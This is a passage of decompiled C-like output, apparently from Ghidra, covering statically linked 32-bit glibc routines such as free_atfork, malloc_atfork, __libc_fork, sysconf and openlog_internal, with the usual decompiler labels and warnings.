      ppcVar15[-2] = "======= Backtrace: =========\n";
      ppcVar15[-3] = (char *)local_524;
      ppcVar15[-4] = (char *)0x80ae74a;
      __write_nocancel();
      ppcVar15[-4] = (char *)local_524;
      ppcVar15[-5] = (char *)(iVar13 + -1);
      ppcVar15[-6] = local_114;
      ppcVar15[-7] = (char *)0x80ae760;
      backtrace_symbols_fd();
      ppcVar15[-7] = (char *)0x1d;
      ppcVar15[-8] = "======= Memory map: ========\n";
      ppcVar15[-9] = (char *)local_524;
      ppcVar15[-10] = (char *)0x80ae772;
      __write_nocancel();
      ppcVar15[-1] = (char *)0x0;
      ppcVar15[-2] = "/proc/self/maps";
      ppcVar15[-3] = (char *)0x80ae781;
      uVar6 = __open_nocancel();
      do {
        ppcVar15[-1] = (char *)0x400;
        ppcVar15[-2] = local_518;
        ppcVar15[-3] = (char *)uVar6;
        ppcVar15[-4] = (char *)0x80ae7b0;
        iVar13 = __read_nocancel();
        if (iVar13 < 1) break;
        ppcVar15[-1] = (char *)iVar13;
        ppcVar15[-2] = local_518;
        ppcVar15[-3] = (char *)local_524;
        ppcVar15[-4] = (char *)0x80ae79d;
        iVar7 = __write_nocancel();
      } while (iVar13 == iVar7);
      pcVar1 = (code *)swi(0x80);
      (*pcVar1)();
      *ppcVar15 = &UNK_080ae7c7;
      abort();
    }
  }
  ppcVar15[-1] = (char *)0x80ae721;
  abort();
}

// ---- free_atfork @ 080b3f3c ----

/* WARNING: Instruction at (ram,0x080b3f9c) overlaps instruction at (ram,0x080b3f9b)
    */

int * __regparm1 free_atfork(int *param_1,int param_2)

{
  uint uVar1;
  int iVar2;
  size_t __len;
  int extraout_EDX;
  int *piVar3;
  int in_GS_OFFSET;
  bool bVar4;
  
  if (param_2 != 0) {
    uVar1 = *(uint *)(param_2 + -4);
    if ((uVar1 & 2) != 0) {
      DAT_08139c0c = DAT_08139c0c + -1;
      __len = (uVar1 & 0xfffffff8) + *(int *)(param_2 + -8);
      DAT_08139c1c = DAT_08139c1c - __len;
      piVar3 = (int *)munmap((void *)((param_2 - 8U) - *(int *)(param_2 + -8)),__len);
      return piVar3;
    }
    if ((uVar1 & 4) == 0) {
      piVar3 = &main_arena;
    }
    else {
      piVar3 = *(int **)(param_2 - 8U & 0xfff00000);
    }
    iVar2 = *(int *)(in_GS_OFFSET + -8);
    if (iVar2 != -1) {
      if (*(int *)(in_GS_OFFSET + 0xc) == 0) {
        bVar4 = *piVar3 == 0;
        if (bVar4) {
          *piVar3 = 1;
        }
      }
      else {
        LOCK();
        bVar4 = *piVar3 == 0;
        if (bVar4) {
          *piVar3 = 1;
        }
        UNLOCK();
      }
      if (!bVar4) {
        __lll_mutex_lock_wait();
        param_2 = extraout_EDX;
      }
    }
    param_1 = piVar3;
    _int_free(piVar3,param_2);
    if (iVar2 != -1) {
      if (*(int *)(in_GS_OFFSET + 0xc) == 0) {
        *piVar3 = *piVar3 + -1;
      }
      LOCK();
      *piVar3 = *piVar3 + -1;
      UNLOCK();
      if (*piVar3 != 0) {
        param_1 = (int *)__lll_mutex_unlock_wake();
      }
    }
  }
  return param_1;
}

// ---- malloc_atfork @ 080b5bf0 ----

/* WARNING: Instruction at (ram,0x080b5c33) overlaps instruction at (ram,0x080b5c32)
    */

void * malloc_atfork(uint param_1)

{
  void *pvVar1;
  int iVar2;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  uint uVar6;
  undefined1 *puVar7;
  int in_GS_OFFSET;
  
  iVar2 = list_lock;
  if (*(int *)(in_GS_OFFSET + -8) != -1) {
    if (*(int *)(in_GS_OFFSET + 0xc) == 0) {
      if (list_lock == 0) {
        list_lock = 1;
      }
    }
    else {
      LOCK();
      if (list_lock == 0) {
        list_lock = 1;
      }
      UNLOCK();
    }
    if (iVar2 != 0) {
      __lll_mutex_lock_wait();
    }
    if (*(int *)(in_GS_OFFSET + 0xc) == 0) {
      list_lock = list_lock + -1;
    }
    LOCK();
    list_lock = list_lock + -1;
    UNLOCK();
    if (list_lock != 0) {
      __lll_mutex_unlock_wake();
    }
    pvVar1 = malloc(param_1);
    return pvVar1;
  }
  if (save_malloc_hook != malloc_check) {
    pvVar1 = (void *)_int_malloc();
    return pvVar1;
  }
  iVar2 = top_check();
  if (iVar2 < 0) {
    pvVar1 = (void *)0x0;
  }
  else {
    pvVar1 = (void *)_int_malloc(&main_arena,param_1 + 1);
    if (pvVar1 != (void *)0x0) {
      uVar4 = (*(uint *)((int)pvVar1 + -4) & 0xfffffff8) -
              ((-(uint)((*(uint *)((int)pvVar1 + -4) & 2) == 0) & 0xfffffffc) + 9);
      if (param_1 < uVar4) {
        uVar3 = uVar4 - param_1;
        uVar5 = uVar4;
        if (0xff < uVar3) {
          puVar7 = (undefined1 *)((int)pvVar1 + uVar4);
          uVar6 = uVar3;
          do {
            uVar6 = uVar6 - 0xff;
            *puVar7 = 0xff;
            uVar5 = uVar5 - 0xff;
            if (uVar5 <= param_1) goto LAB_080b5d13;
            puVar7 = puVar7 + -0xff;
          } while (0xff < uVar6 + (param_1 - uVar4) + uVar3);
        }
        *(char *)((int)pvVar1 + uVar5) = (char)uVar5 - (char)param_1;
      }
LAB_080b5d13:
      *(byte *)((int)pvVar1 + param_1) =
           (byte)((int)pvVar1 - 8U >> 3) ^ (byte)((int)pvVar1 - 8U >> 0xb);
    }
  }
  return pvVar1;
}

// ---- __libc_fork @ 080b9818 ----

uint __libc_fork(void)

{
  code *pcVar1;
  int iVar2;
  int iVar3;
  int *piVar4;
  int *piVar5;
  int *piVar6;
  int *piVar7;
  undefined4 *puVar8;
  undefined4 *puVar9;
  int in_GS_OFFSET;
  int local_3c;
  int *local_38;
  uint local_2c;
  undefined4 local_28 [6];
  
  piVar5 = __fork_handlers;
  piVar4 = &local_3c;
  if (__fork_handlers == (int *)0x0) {
    local_38 = (int *)0x0;
  }
  else {
    do {
      iVar2 = piVar5[5];
      do {
      } while (iVar2 == 0);
      LOCK();
      iVar3 = piVar5[5];
      if (iVar2 == iVar3) {
        piVar5[5] = iVar2 + 1;
        iVar3 = iVar2;
      }
      UNLOCK();
    } while (iVar2 != iVar3);
    piVar6 = &local_3c;
    piVar7 = (int *)0x0;
    while( true ) {
      pcVar1 = (code *)piVar5[1];
      if (pcVar1 != (code *)0x0) {
        *(undefined4 *)((int)piVar6 + -4) = 0x80b991c;
        (*pcVar1)();
      }
      piVar4 = (int *)((int)piVar6 + -0x18);
      local_38 = (int *)((uint)((int)piVar6 + -9) & 0xfffffff0);
      *local_38 = (int)piVar5;
      local_38[1] = (int)piVar7;
      piVar5 = (int *)*piVar5;
      if (piVar5 == (int *)0x0) break;
      LOCK();
      piVar5[5] = piVar5[5] + 1;
      UNLOCK();
      piVar6 = (int *)((int)piVar6 + -0x18);
      piVar7 = local_38;
    }
  }
  piVar4[-1] = 0x80b983b;
  _IO_list_lock();
  local_3c = *(int *)(in_GS_OFFSET + 0x4c);
  *(int *)(in_GS_OFFSET + 0x4c) = -local_3c;
  pcVar1 = (code *)swi(0x80);
  local_2c = (*pcVar1)();
  piVar5 = piVar4 + 1;
  if (local_2c < 0xfffff001) {
    if (local_2c == 0) {
      if (__fork_generation_pointer != (int *)0x0) {
        *__fork_generation_pointer = *__fork_generation_pointer + 4;
      }
      *(undefined4 *)(in_GS_OFFSET + 0x4c) = *(undefined4 *)(in_GS_OFFSET + 0x48);
      *piVar4 = 0x80b9965;
      iVar2 = _IO_iter_begin();
      while( true ) {
        *piVar4 = 0x80b996c;
        iVar3 = _IO_iter_end();
        if (iVar2 == iVar3) break;
        *piVar4 = iVar2;
        piVar4[-1] = 0x80b9976;
        iVar3 = _IO_iter_file();
        puVar8 = *(undefined4 **)(iVar3 + 0x48);
        puVar8[2] = 0;
        puVar8[1] = 0;
        *puVar8 = 0;
        piVar4[-1] = iVar2;
        piVar4[-2] = 0x80b9993;
        iVar2 = _IO_iter_next();
      }
      *piVar4 = 0x80b999e;
      _IO_list_resetlock();
      puVar8 = &C_21_9417;
      puVar9 = local_28;
      for (iVar2 = 6; iVar2 != 0; iVar2 = iVar2 + -1) {
        *puVar9 = *puVar8;
        puVar8 = puVar8 + 1;
        puVar9 = puVar9 + 1;
      }
      puVar8 = local_28;
      puVar9 = &_dl_load_lock;
      for (iVar2 = 6; iVar2 != 0; iVar2 = iVar2 + -1) {
        *puVar9 = *puVar8;
        puVar8 = puVar8 + 1;
        puVar9 = puVar9 + 1;
      }
      for (; local_38 != (int *)0x0; local_38 = (int *)local_38[1]) {
        iVar2 = *local_38;
        pcVar1 = *(code **)(iVar2 + 0xc);
        if (pcVar1 != (code *)0x0) {
          *piVar4 = 0x80b99d5;
          (*pcVar1)();
          iVar2 = *local_38;
        }
        *(int *)(iVar2 + 0x14) = *(int *)(iVar2 + 0x14) + -1;
      }
      __fork_lock = 0;
      return local_2c;
    }
  }
  else {
    *(uint *)(in_GS_OFFSET + -0x18) = -local_2c;
    local_2c = 0xffffffff;
  }
  *(int *)(in_GS_OFFSET + 0x4c) = local_3c;
  *piVar4 = 0x80b9899;
  _IO_list_unlock();
  for (; local_38 != (int *)0x0; local_38 = (int *)local_38[1]) {
    iVar2 = *local_38;
    pcVar1 = *(code **)(iVar2 + 8);
    if (pcVar1 != (code *)0x0) {
      *(undefined4 *)((int)piVar5 + -4) = 0x80b98b9;
      (*pcVar1)();
      iVar2 = *local_38;
    }
    LOCK();
    piVar6 = (int *)(iVar2 + 0x14);
    *piVar6 = *piVar6 + -1;
    UNLOCK();
    if ((*piVar6 == 0) && (*(int *)(iVar2 + 0x18) != 0)) {
      pcVar1 = (code *)swi(0x80);
      (*pcVar1)();
      piVar5 = (int *)((int)piVar5 + 4);
    }
  }
  return local_2c;
}

// ---- execve @ 080b9a18 ----

int execve(char *__path,char **__argv,char **__envp)

{
  code *pcVar1;
  uint uVar2;
  int in_GS_OFFSET;
  
  pcVar1 = (code *)swi(0x80);
  uVar2 = (*pcVar1)();
  if (uVar2 < 0xfffff001) {
    return uVar2;
  }
  *(uint *)(in_GS_OFFSET + -0x18) = -uVar2;
  return -1;
}

// ---- sysconf @ 080b9d04 ----
long sysconf(int __name)

{
  code *pcVar1;
  int iVar2;
  int iVar3;
  long lVar4;
  uint uVar5;
  char *pcVar6;
  void *pvVar7;
  uint uVar8;
  int extraout_EDX;
  uint uVar9;
  uint *puVar10;
  int in_GS_OFFSET;
  byte in_AF;
  byte in_TF;
  byte in_IF;
  byte in_NT;
  byte in_AC;
  byte in_VIF;
  byte in_VIP;
  byte in_ID;
  uint uVar11;
  undefined4 local_64;
  uint local_60;
  undefined4 local_5c;
  uint local_58;
  char local_51;
  uint local_50;
  int local_4c;
  int local_48;
  uint local_44;
  uint local_3c [10];
  uint *local_14;
  
  if (__name - 0x8aU < 2) {
    return -1;
  }
  local_60 = __name - 0xb9;
  uVar5 = __name - 199;
  if (local_60 < 0xe || uVar5 == 0) {
    uVar11 = (uint)(in_NT & 1) * 0x4000 | (uint)SBORROW4(local_60,0xe) * 0x800 |
             (uint)(in_IF & 1) * 0x200 | (uint)(in_TF & 1) * 0x100 | (uint)((int)uVar5 < 0) * 0x80 |
             (uint)(uVar5 == 0) * 0x40 | (uint)(in_AF & 1) * 0x10 |
             (uint)((POPCOUNT(uVar5 & 0xff) & 1U) == 0) * 4 | (uint)(local_60 < 0xe) |
             (uint)(in_ID & 1) * 0x200000 | (uint)(in_VIP & 1) * 0x100000 |
             (uint)(in_VIF & 1) * 0x80000 | (uint)(in_AC & 1) * 0x40000;
    uVar5 = uVar11 ^ 0x240000;
    uVar11 = ((uint)((uVar5 & 0x4000) != 0) * 0x4000 | (uint)((uVar5 & 0x800) != 0) * 0x800 |
              (uint)((uVar5 & 0x200) != 0) * 0x200 | (uint)((uVar5 & 0x100) != 0) * 0x100 |
              (uint)((uVar5 & 0x80) != 0) * 0x80 | (uint)((uVar5 & 0x40) != 0) * 0x40 |
              (uint)((uVar5 & 0x10) != 0) * 0x10 | (uint)((uVar5 & 4) != 0) * 4 |
              (uint)((uVar5 & 1) != 0) | (uint)((uVar5 & 0x200000) != 0) * 0x200000 |
             (uint)((uVar5 & 0x40000) != 0) * 0x40000) ^ uVar11;
    if (uVar11 == 0) {
      return -1;
    }
    if ((uVar11 & 0x200000) == 0) {
      switch(local_60) {
      case 0:
      case 3:
        goto LAB_080b9d75;
      case 1:
      case 4:
        goto switchD_080b9d5b_caseD_b9;
      case 2:
      case 5:
        goto LAB_080b9d75;
      default:
        goto switchD_080b9d5b_caseD_17;
      }
    }
    puVar10 = (uint *)cpuid_basic_info(0);
    if (puVar10[1] == 0x756e6547) {
      if (((puVar10[3] == 0x6c65746e) && (puVar10[2] == 0x49656e69)) && (1 < *puVar10)) {
        local_48 = ((int)local_60 / 3) * 3 + 0xb9;
        local_4c = __name - local_48;
        local_44 = 0;
        local_58 = 1;
        local_51 = '\0';
        local_5c = 0x756e6547;
        local_64 = 0x49656e69;
LAB_080ba10a:
        uVar5 = local_44 + 1;
        if (local_44 < local_58) {
          puVar10 = (uint *)cpuid_cache_tlb_info(2);
          uVar11 = *puVar10;
          uVar9 = puVar10[1];
          local_50 = puVar10[2];
          uVar8 = puVar10[3];
          if (uVar5 == 1) {
            local_58 = uVar11 & 0xff;
            uVar11 = uVar11 & 0xffffff00;
          }
          local_44 = uVar5;
          if ((-1 < (int)uVar11) && (uVar11 != 0)) {
            if (local_48 == 0xc2) {
              do {
                local_3c[0] = uVar11 & 0xff;
                if (local_3c[0] == 0x40) {
                  local_51 = '\x01';
                  break;
                }
                pvVar7 = bsearch(local_3c,intel_02_known,0x1f,0x14,intel_02_known_compare);
                if ((pvVar7 != (void *)0x0) && (local_48 == *(int *)((int)pvVar7 + 4)))
                goto LAB_080ba188;
                uVar11 = uVar11 >> 8;
              } while (uVar11 != 0);
            }
            else {
              do {
                local_3c[0] = uVar11 & 0xff;
                if (local_3c[0] == 0x40) {
                  local_51 = '\x01';
                }
                else {
                  pvVar7 = bsearch(local_3c,intel_02_known,0x1f,0x14,intel_02_known_compare);
                  if ((pvVar7 != (void *)0x0) && (local_48 == *(int *)((int)pvVar7 + 4)))
                  goto LAB_080ba188;
                }
                uVar11 = uVar11 >> 8;
              } while (uVar11 != 0);
            }
          }
          goto LAB_080ba1a8;
        }
        if ((__name - 0xbfU < 6) && (local_51 != '\0')) {
          return -1;
        }
      }
switchD_080b9d5b_caseD_b9:
      uVar11 = 0;
    }
    else {
      if (((puVar10[1] != 0x68747541) || (puVar10[3] != 0x444d4163)) || (puVar10[2] != 0x69746e65))
      goto switchD_080b9d5b_caseD_b9;
      puVar10 = (uint *)cpuid(0x80000000);
      if ((0xc1 < __name) || (uVar5 = (0xbe < __name) + 0x80000005, *puVar10 < uVar5))
      goto switchD_080b9d5b_caseD_b9;
      if (uVar5 == 0) {
        iVar2 = cpuid_basic_info(0);
      }
      else if (uVar5 == 1) {
        iVar2 = cpuid_Version_info(1);
      }
      else if (uVar5 == 2) {
        iVar2 = cpuid_cache_tlb_info(2);
      }
      else if (uVar5 == 3) {
        iVar2 = cpuid_serial_info(3);
      }
      else if (uVar5 == 4) {
        iVar2 = cpuid_Deterministic_Cache_Parameters_info(4);
      }
      else if (uVar5 == 5) {
        iVar2 = cpuid_MONITOR_MWAIT_Features_info(5);
      }
      else if (uVar5 == 6) {
        iVar2 = cpuid_Thermal_Power_Management_info(6);
      }
      else if (uVar5 == 7) {
        iVar2 = cpuid_Extended_Feature_Enumeration_info(7);
      }
      else if (uVar5 == 9) {
        iVar2 = cpuid_Direct_Cache_Access_info(9);
      }
      else if (uVar5 == 10) {
        iVar2 = cpuid_Architectural_Performance_Monitoring_info(10);
      }
      else if (uVar5 == 0xb) {
        iVar2 = cpuid_Extended_Topology_info(0xb);
      }
      else if (uVar5 == 0xd) {
        iVar2 = cpuid_Processor_Extended_States_info(0xd);
      }
      else if (uVar5 == 0xf) {
        iVar2 = cpuid_Quality_of_Service_info(0xf);
      }
      else if (uVar5 == 0x80000002) {
        iVar2 = cpuid_brand_part1_info(0x80000002);
      }
      else if (uVar5 == 0x80000003) {
        iVar2 = cpuid_brand_part2_info(0x80000003);
      }
      else if (uVar5 == 0x80000004) {
        iVar2 = cpuid_brand_part3_info(0x80000004);
      }
      else {
        iVar2 = cpuid(uVar5);
      }
      puVar10 = (uint *)(iVar2 + 0xc);
      if (__name < 0xbc) {
        __name = __name + 3;
        puVar10 = (uint *)(iVar2 + 8);
      }
      uVar5 = *puVar10;
      switch(__name) {
      case 0xbc:
        uVar11 = uVar5 >> 0xe & 0x3fc00;
        break;
      case 0xbd:
        uVar11 = uVar5 >> 0x10 & 0xff;
        if (uVar11 == 0xff) {
          uVar11 = (uVar5 >> 0x10) * 4 & 0x3fc00;
        }
        break;
      case 0xbf:
        if ((uVar5 & 0xf000) != 0) {
          return uVar5 >> 6 & 0x3fffc00;
        }
        goto switchD_080b9d5b_caseD_b9;
      case 0xc0:
        uVar5 = uVar5 >> 0xc;
        switch(uVar5 & 0xf) {
        case 0:
        case 1:
        case 2:
        case 4:
          uVar11 = uVar5 & 0xf;
          break;
        default:
          goto switchD_080b9d5b_caseD_b9;
        case 6:
          goto LAB_080b9d75;
        case 8:
          goto LAB_080b9d75;
        case 0xf:
          uVar11 = (uVar5 & 0xffff0) << 6;
        }
        break;
      case 0xc1:
        if ((uVar5 & 0xf000) == 0) goto switchD_080b9d5b_caseD_b9;
      case 0xbe:
        uVar11 = uVar5 & 0xff;
        break;
      default:
        goto switchD_080b9d5b_caseD_17;
      }
    }
    return uVar11;
  }
  if (__name == 0x22) {
    pcVar6 = "/proc/sys/kernel/rtsig-max";
LAB_080b9d85:
    iVar2 = __open_nocancel(pcVar6,0);
    puVar10 = &local_64;
    if (iVar2 != -1) {
      do {
        iVar3 = __read_nocancel(iVar2,local_3c,0x1f);
        if (iVar3 != -1) break;
      } while (*(int *)(in_GS_OFFSET + -0x18) == 4);
      pcVar1 = (code *)swi(0x80);
      (*pcVar1)();
      puVar10 = &local_60;
      if (0 < extraout_EDX) {
        *(undefined1 *)((int)local_3c + extraout_EDX) = 0;
        local_64 = 0;
        lVar4 = __strtol_internal(local_3c,&local_14,10);
        puVar10 = &local_60;
        if (local_3c != local_14) {
          if ((char)*local_14 == '\0') {
            return lVar4;
          }
          puVar10 = &local_60;
          if ((char)*local_14 == '\n') {
            return lVar4;
          }
        }
      }
    }
  }
  else {
    if (__name == 0x95) {
      pcVar1 = (code *)swi(0x80);
      uVar5 = (*pcVar1)();
      if (uVar5 < 0xfffff001) {
        return 0x30db0;
      }
      return -1;
    }
    puVar10 = &local_64;
    if (__name == 3) {
      pcVar6 = "/proc/sys/kernel/ngroups_max";
      goto LAB_080b9d85;
    }
  }
  switch(__name) {
  case 0:
    return 0x20000;
  case 1:
    return 999;
  case 2:
    *(undefined4 *)((int)puVar10 + -4) = 0x80b9fa2;
    lVar4 = __getclktck();
    return lVar4;
  case 3:
    return 0x10000;
  case 4:
    *(undefined4 *)((int)puVar10 + -4) = 0x80b9f84;
    iVar2 = getdtablesize();
    return iVar2;
  case 5:
  case 0x6c:
LAB_080b9d75:
    return 0x10;
  case 6:
    *(undefined4 *)((int)puVar10 + -4) = 0x80b9f6c;
    iVar2 = __tzname_max();
    if (iVar2 < 7) {
      return 6;
    }
    *(undefined4 *)((int)puVar10 + -4) = 0x80ba322;
    lVar4 = __tzname_max();
    return lVar4;
  case 7:
  case 8:
  case 0x5b:
  case 0x5c:
  case 0x5d:
  case 0x5e:
  case 0x62:
  case 99:
  case 100:
  case 0x7d:
  case 0x7e:
  case 0x81:
  case 0x82:
  case 0x9b:
  case 0x9d:
  case 0xb0:
  case 0xb1:
    return 1;
  case 9:
  case 10:
  case 0xb:
  case 0xc:
  case 0xd:
  case 0xe:
  case 0xf:
  case 0x10:
  case 0x11:
  case 0x12:
  case 0x13:
  case 0x14:
  case 0x15:
  case 0x16:
  case 0x1d:
  case 0x2e:
  case 0x2f:
  case 0x30:
  case 0x33:
  case 0x34:
  case 0x43:
  case 0x44:
  case 0x4d:
  case 0x4e:
  case 0x4f:
  case 0x52:
  case 0x5f:
  case 0x84:
  case 0x85:
  case 0x89:
  case 0x99:
  case 0x9a:
  case 0x9f:
  case 0xa4:
  case 0xeb:
  case 0xec:
    return 0x30db0;
  case 0x17:
  case 0x18:
  case 0x1b:
  case 0x20:
  case 0x21:
  case 0x22:
  case 0x23:
  case 0x31:
  case 0x32:
  case 0x35:
  case 0x36:
  case 0x37:
  case 0x38:
  case 0x39:
  case 0x3a:
  case 0x3b:
  case 0x3d:
  case 0x3e:
  case 0x3f:
  case 0x40:
  case 0x41:
  case 0x42:
  case 0x4c:
  case 0x50:
  case 0x51:
  case 0x60:
  case 0x61:
  case 0x74:
  case 0x75:
  case 0x83:
  case 0x86:
  case 0x87:
  case 0x88:
  case 0x8a:
  case 0x8b:
  case 0x8c:
  case 0x8d:
  case 0x8e:
  case 0x8f:
  case 0x90:
  case 0x91:
  case 0x92:
  case 0x93:
  case 0x94:
  case 0x95:
  case 0x96:
  case 0x97:
  case 0x98:
  case 0x9c:
  case 0x9e:
  case 0xa0:
  case 0xa1:
  case 0xa2:
  case 0xa3:
  case 0xa5:
  case 0xa6:
  case 0xa7:
  case 0xa8:
  case 0xa9:
  case 0xaa:
  case 0xab:
  case 0xac:
  case 0xad:
  case 0xae:
  case 0xaf:
  case 0xb5:
  case 0xb6:
  case 0xb7:
  case 0xb8:
switchD_080b9d5b_caseD_17:
    return -1;
  case 0x19:
  case 0x6d:
    return 0x14;
  case 0x1a:
  case 0x57:
  case 0x68:
  case 0x79:
  case 0x7a:
  case 0x7b:
  case 0x7c:
    return 0x7fffffff;
  case 0x1c:
    return 0x8000;
  case 0x1e:
    *(undefined4 *)((int)puVar10 + -4) = 0x80b9f58;
    iVar2 = getpagesize();
    return iVar2;
  case 0x1f:
  case 0x2a:
  case 0x48:
  case 0x6a:
  case 0x6b:
    return 0x20;
  case 0x24:
  case 0x26:
    return 99;
  case 0x25:
  case 0x2b:
  case 0x2d:
  case 0x78:
    return 0x800;
  case 0x27:
    return 1000;
  case 0x28:
  case 0x73:
    return 0xff;
  default:
    *(undefined4 *)(in_GS_OFFSET + -0x18) = 0x16;
    return -1;
  case 0x2c:
  case 0x6e:
  case 0x71:
    return 0x7fff;
  case 0x3c:
  case 0x45:
  case 0x46:
  case 0x4a:
    return 0x400;
  case 0x47:
    return 0x100;
  case 0x49:
  case 0x5a:
    return 4;
  case 0x4b:
    return 0x4000;
  case 0x53:
    *(undefined4 *)((int)puVar10 + -4) = 0x80b9ea4;
    iVar2 = get_nprocs_conf();
    return iVar2;
  case 0x54:
    *(undefined4 *)((int)puVar10 + -4) = 0x80b9e9a;
    iVar2 = get_nprocs_conf();
    return iVar2;
  case 0x55:
    *(undefined4 *)((int)puVar10 + -4) = 0x80b9e90;
    lVar4 = get_phys_pages();
    return lVar4;
  case 0x56:
    *(undefined4 *)((int)puVar10 + -4) = 0x80b9f3a;
    lVar4 = get_avphys_pages();
    return lVar4;
  case 0x58:
LAB_080b9d75:
    return 0x2000;
  case 0x59:
    return 500;
  case 0x65:
LAB_080b9d75:
    return 8;
  case 0x66:
  case 0x6f:
    return 0x7f;
  case 0x67:
  case 0x70:
    return -0x80;
  case 0x69:
    return -0x80000000;
  case 0x72:
    return -0x8000;
  case 0x76:
    return 0xffff;
  case 0x77:
    return 0x1000;
  case 0x7f:
  case 0xb2:
    *(undefined4 *)((int)puVar10 + -4) = 0x80b9e62;
    lVar4 = __sysconf_check_spec();
    return lVar4;
  case 0x80:
  case 0xb3:
    *(undefined4 *)((int)puVar10 + -4) = 0x80b9e53;
    lVar4 = __sysconf_check_spec();
    return lVar4;
  case 0xb4:
    return 0x40;
  case 0xb9:
  case 0xba:
  case 0xbb:
  case 0xbc:
  case 0xbd:
  case 0xbe:
  case 0xbf:
  case 0xc0:
  case 0xc1:
  case 0xc2:
  case 0xc3:
  case 0xc4:
  case 0xc5:
  case 0xc6:
    goto switchD_080b9d5b_caseD_b9;
  }
LAB_080ba188:
  if (local_4c == 0) {
    iVar2 = *(int *)((int)pvVar7 + 8);
  }
  else if (local_4c == 1) {
    iVar2 = *(int *)((int)pvVar7 + 0xc);
  }
  else {
    iVar2 = *(int *)((int)pvVar7 + 0x10);
  }
  if (iVar2 != 0) {
    return iVar2;
  }
LAB_080ba1a8:
  if ((-1 < (int)uVar9) && (uVar9 != 0)) {
    if (local_48 == 0xc2) {
      do {
        local_3c[0] = uVar9 & 0xff;
        if (local_3c[0] == 0x40) {
          local_51 = '\x01';
          break;
        }
        pvVar7 = bsearch(local_3c,intel_02_known,0x1f,0x14,intel_02_known_compare);
        if ((pvVar7 != (void *)0x0) && (local_48 == *(int *)((int)pvVar7 + 4))) goto LAB_080ba200;
        uVar9 = uVar9 >> 8;
      } while (uVar9 != 0);
    }
    else {
      do {
        local_3c[0] = uVar9 & 0xff;
        if (local_3c[0] == 0x40) {
          local_51 = '\x01';
        }
        else {
          pvVar7 = bsearch(local_3c,intel_02_known,0x1f,0x14,intel_02_known_compare);
          if ((pvVar7 != (void *)0x0) && (local_48 == *(int *)((int)pvVar7 + 4))) goto LAB_080ba200;
        }
        uVar9 = uVar9 >> 8;
      } while (uVar9 != 0);
    }
  }
LAB_080ba220:
  if ((-1 < (int)uVar8) && (uVar8 != 0)) {
    if (local_48 == 0xc2) {
      do {
        local_3c[0] = uVar8 & 0xff;
        if (local_3c[0] == 0x40) {
          local_51 = '\x01';
          break;
        }
        pvVar7 = bsearch(local_3c,intel_02_known,0x1f,0x14,intel_02_known_compare);
        if ((pvVar7 != (void *)0x0) && (local_48 == *(int *)((int)pvVar7 + 4))) goto LAB_080ba278;
        uVar8 = uVar8 >> 8;
      } while (uVar8 != 0);
    }
    else {
      do {
        local_3c[0] = uVar8 & 0xff;
        if (local_3c[0] == 0x40) {
          local_51 = '\x01';
        }
        else {
          pvVar7 = bsearch(local_3c,intel_02_known,0x1f,0x14,intel_02_known_compare);
          if ((pvVar7 != (void *)0x0) && (local_48 == *(int *)((int)pvVar7 + 4))) goto LAB_080ba278;
        }
        uVar8 = uVar8 >> 8;
      } while (uVar8 != 0);
    }
  }
LAB_080ba298:
  if ((-1 < (int)local_50) && (local_50 != 0)) {
    if (local_48 == 0xc2) {
      do {
        local_3c[0] = local_50 & 0xff;
        if (local_3c[0] == 0x40) {
          local_51 = '\x01';
          break;
        }
        pvVar7 = bsearch(local_3c,intel_02_known,0x1f,0x14,intel_02_known_compare);
        if ((pvVar7 != (void *)0x0) && (*(int *)((int)pvVar7 + 4) == 0xc2)) goto LAB_080ba2ee;
        local_50 = local_50 >> 8;
      } while (local_50 != 0);
    }
    else {
      do {
        local_3c[0] = local_50 & 0xff;
        if (local_3c[0] == 0x40) {
          local_51 = '\x01';
        }
        else {
          pvVar7 = bsearch(local_3c,intel_02_known,0x1f,0x14,intel_02_known_compare);
          if ((pvVar7 != (void *)0x0) && (local_48 == *(int *)((int)pvVar7 + 4))) goto LAB_080ba2ee;
        }
        local_50 = local_50 >> 8;
      } while (local_50 != 0);
    }
  }
  goto LAB_080ba10a;
LAB_080ba200:
  if (local_4c == 0) {
    iVar2 = *(int *)((int)pvVar7 + 8);
  }
  else if (local_4c == 1) {
    iVar2 = *(int *)((int)pvVar7 + 0xc);
  }
  else {
    iVar2 = *(int *)((int)pvVar7 + 0x10);
  }
  if (iVar2 != 0) {
    return iVar2;
  }
  goto LAB_080ba220;
LAB_080ba278:
  if (local_4c == 0) {
    iVar2 = *(int *)((int)pvVar7 + 8);
  }
  else if (local_4c == 1) {
    iVar2 = *(int *)((int)pvVar7 + 0xc);
  }
  else {
    iVar2 = *(int *)((int)pvVar7 + 0x10);
  }
  if (iVar2 != 0) {
    return iVar2;
  }
  goto LAB_080ba298;
LAB_080ba2ee:
  if (local_4c == 0) {
    iVar2 = *(int *)((int)pvVar7 + 8);
  }
  else if (local_4c == 1) {
    iVar2 = *(int *)((int)pvVar7 + 0xc);
  }
  else {
    iVar2 = *(int *)((int)pvVar7 + 0x10);
  }
  if (iVar2 != 0) {
    return iVar2;
  }
  goto LAB_080ba10a;
}

// ---- openlog_internal @ 080bac80 ----

int __regparm3 openlog_internal(int param_1,uint param_2,uint param_3)

{
  undefined4 uVar1;
  uint uVar2;
  int iVar3;
  int in_GS_OFFSET;
  int __fd;
  int iVar4;
  
  if (param_1 != 0) {
    LogTag = param_1;
  }
  uVar2 = LogFacility;
  if ((param_3 != 0) && (uVar2 = param_3, (param_3 & 0xfffffc07) != 0)) {
    uVar2 = LogFacility;
  }
  LogFacility = uVar2;
  iVar4 = 2;
  LogStat = param_2;
  while( true ) {
    if (LogFile == -1) {
      SyslogAddr._0_2_ = 1;
      strncpy(SyslogAddr + 2,"/dev/log",0xe);
      if ((LogStat & 8) != 0) {
        LogFile = socket(1,LogType,0);
        if (LogFile == -1) {
          return -1;
        }
        fcntl(LogFile,2,1);
      }
      if (LogFile == -1) {
        return -1;
      }
    }
    if (connected != 0) {
      return LogFile;
    }
    uVar1 = *(undefined4 *)(in_GS_OFFSET + -0x18);
    iVar3 = connect(LogFile,(sockaddr *)SyslogAddr,0x10);
    __fd = LogFile;
    if (iVar3 + 1 != 0) break;
    iVar3 = *(int *)(in_GS_OFFSET + -0x18);
    LogFile = -1;
    close(__fd);
    *(undefined4 *)(in_GS_OFFSET + -0x18) = uVar1;
    if (iVar3 != 0x5b) {
      return __fd;
    }
    LogType = (LogType != 2) + 1;
    iVar4 = iVar4 + -1;
    if (iVar4 == 0) {
      return LogType;
    }
  }
  connected = 1;
  return iVar3 + 1;
}

// ---- vsyslog @ 080bae9c ----

